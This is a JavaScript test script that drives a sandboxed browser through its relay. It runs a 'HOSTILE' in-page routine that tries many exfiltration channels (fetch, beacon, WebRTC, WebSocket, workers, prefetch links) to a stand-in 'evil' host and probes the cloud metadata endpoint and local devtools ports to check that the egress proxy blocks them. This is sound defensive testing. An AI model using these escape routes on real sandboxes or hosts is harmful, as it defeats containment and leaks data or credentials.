// Drives the sandboxed browser from outside its sandbox, over the relay, as its maker does: opens the listed page, has it
// try every way out a page has, and prints what each came to as JSON. Arguments: the relay's address, the listed host,
// another host, that host's address. The secret is on stdin.
import { readFileSync } from "node:fs";

const [relay, listed, evil, address] = process.argv.slice(2);
const socket = new WebSocket(relay, { headers: { "x-agentrun-browser-secret": readFileSync(0, "utf8").trim() } });
const waiting = new Map();
/** The plain requests the proxy itself answered, with a refusal: to a page that may not read it, an answer like any other. */
const refused = new Map();
let next = 0;
await new Promise((done, failed) => {
	socket.onopen = done;
	socket.onerror = () => failed(new Error("the relay did not open"));
});
socket.onmessage = ({ data }) => {
	const message = JSON.parse(data);
	const { response } = message.params ?? {};
	if (message.method === "Network.responseReceived" && response.headers["x-egress-refused"]) refused.set(response.url, `refused by the proxy: ${response.headers["x-egress-refused"]}`);
	if (message.id === undefined) return;
	waiting.get(message.id)?.(message);
	waiting.delete(message.id);
};
const send = (method, params = {}, sessionId) =>
	new Promise((done, failed) => {
		waiting.set(++next, (message) => (message.error ? failed(new Error(`${method}: ${message.error.message}`)) : done(message.result)));
		socket.send(JSON.stringify({ id: next, method, params, ...(sessionId ? { sessionId } : {}) }));
	});
/** The size of the page a tab shows. */
async function sizeOf(targetId) {
	const { sessionId } = await send("Target.attachToTarget", { targetId, flatten: true });
	return (await send("Runtime.evaluate", { expression: "[innerWidth, innerHeight]", returnByValue: true }, sessionId)).result.value;
}
const { targetInfos } = await send("Target.getTargets");
/** The tabs the browser starts with: one. */
const started = await Promise.all(targetInfos.filter(({ type }) => type === "page").map(({ targetId }) => sizeOf(targetId)));

/** A new tab on `url`: its session, once the page has loaded or failed to. */
async function tab(url) {
	const { targetId } = await send("Target.createTarget", { url: "about:blank" });
	const { sessionId } = await send("Target.attachToTarget", { targetId, flatten: true });
	await send("Security.setIgnoreCertificateErrors", { ignore: true }, sessionId);
	await send("Network.enable", {}, sessionId);
	const { errorText } = await send("Page.navigate", { url }, sessionId);
	const run = async (expression) => {
		const { result, exceptionDetails } = await send("Runtime.evaluate", { expression, awaitPromise: true, returnByValue: true }, sessionId);
		if (exceptionDetails) throw new Error(exceptionDetails.exception?.description ?? exceptionDetails.text);
		return result.value;
	};
	for (let tries = 0; tries < 100 && (await run("document.readyState")) !== "complete"; tries++) await new Promise((done) => setTimeout(done, 50));
	return { errorText, run };
}

/** Run in the page: each way out, and "reached" (a request's URL behind it) or why not. */
const HOSTILE = async (listed, evil, address) => {
	const within = (promise) => Promise.race([promise, new Promise((done) => setTimeout(done, 4_000, "nothing came"))]).then(String, (error) => `failed: ${error.message ?? error.type}`);
	const get = (url) => within(fetch(url, { mode: "no-cors" }).then(() => `reached ${url}`));
	const opened = (thing, open, bad) => within(new Promise((done, failed) => ((thing[open] = () => done("reached")), (thing[bad] = () => failed(new Error(bad))))));
	const image = new Image();
	image.src = `https://${evil}/image`;
	for (const rel of ["dns-prefetch", "preconnect", "prefetch"]) document.head.append(Object.assign(document.createElement("link"), { rel, href: `https://${rel}.${evil}/` }));
	const blank = document.body.appendChild(document.createElement("iframe"));
	const worker = new Worker(URL.createObjectURL(new Blob([`fetch("https://${evil}/worker", { mode: "no-cors" }).then(() => postMessage("reached"), (error) => postMessage("failed: " + error.message))`])));
	const candidates = [];
	const peer = new RTCPeerConnection({ iceServers: [{ urls: [`stun:${evil}:3478`, `stun:${address}:3478`] }, { urls: `turn:${address}:3478?transport=tcp`, username: "a", credential: "b" }] });
	peer.onicecandidate = ({ candidate }) => candidate?.candidate && candidates.push(candidate.candidate);
	peer.createDataChannel("out");
	await peer.setLocalDescription(await peer.createOffer());
	const out = {
		fetch: get(`https://${evil}/fetch`),
		subdomain: get(`https://data.${listed}/fetch`),
		plain: get(`http://${evil}/plain`),
		address: get(`https://${address}/address`),
		"listed host, port 80": get(`http://${listed}/`),
		"listed host, port 8443": get(`https://${listed}:8443/`),
		redirect: get("/away"),
		metadata: get("http://169.254.169.254/latest/meta-data/"), // key-gate: denylist a refused test target
		devtools: get("http://127.0.0.1:9222/json/version"),
		relay: get("http://127.0.0.1:8722/"),
		image: opened(image, "onload", "onerror"),
		websocket: opened(new WebSocket(`wss://${evil}/socket`), "onopen", "onerror"),
		"blank frame": within(blank.contentWindow.fetch(`https://${evil}/blank`, { mode: "no-cors" }).then(() => "reached")),
		worker: within(new Promise((done) => (worker.onmessage = ({ data }) => done(data)))),
		webtransport: within(new WebTransport(`https://${address}/transport`).ready.then(() => "reached")),
	};
	navigator.sendBeacon(`https://${evil}/beacon`, "data");
	const results = Object.fromEntries(await Promise.all(Object.entries(out).map(async ([name, came]) => [name, await came])));
	return { results, candidates, own: await get("/own") };
};

const page = await tab(`https://${listed}/`);
const hostile = await page.run(`(${HOSTILE})(${JSON.stringify(listed)}, ${JSON.stringify(evil)}, ${JSON.stringify(address)})`);
for (const [way, came] of Object.entries(hostile.results)) hostile.results[way] = refused.get(came.replace("reached ", "")) ?? came;
const title = await page.run("document.title");
const size = await page.run("[innerWidth, innerHeight]");
const { errorText: away } = await tab(`https://${evil}/navigated`);
await page.run(`location.href = "https://${evil}/left"; 1`);
await new Promise((done) => setTimeout(done, 1_000));
console.log(JSON.stringify({ title, sizes: [...started, size], ...hostile, away }));
process.exit(0);
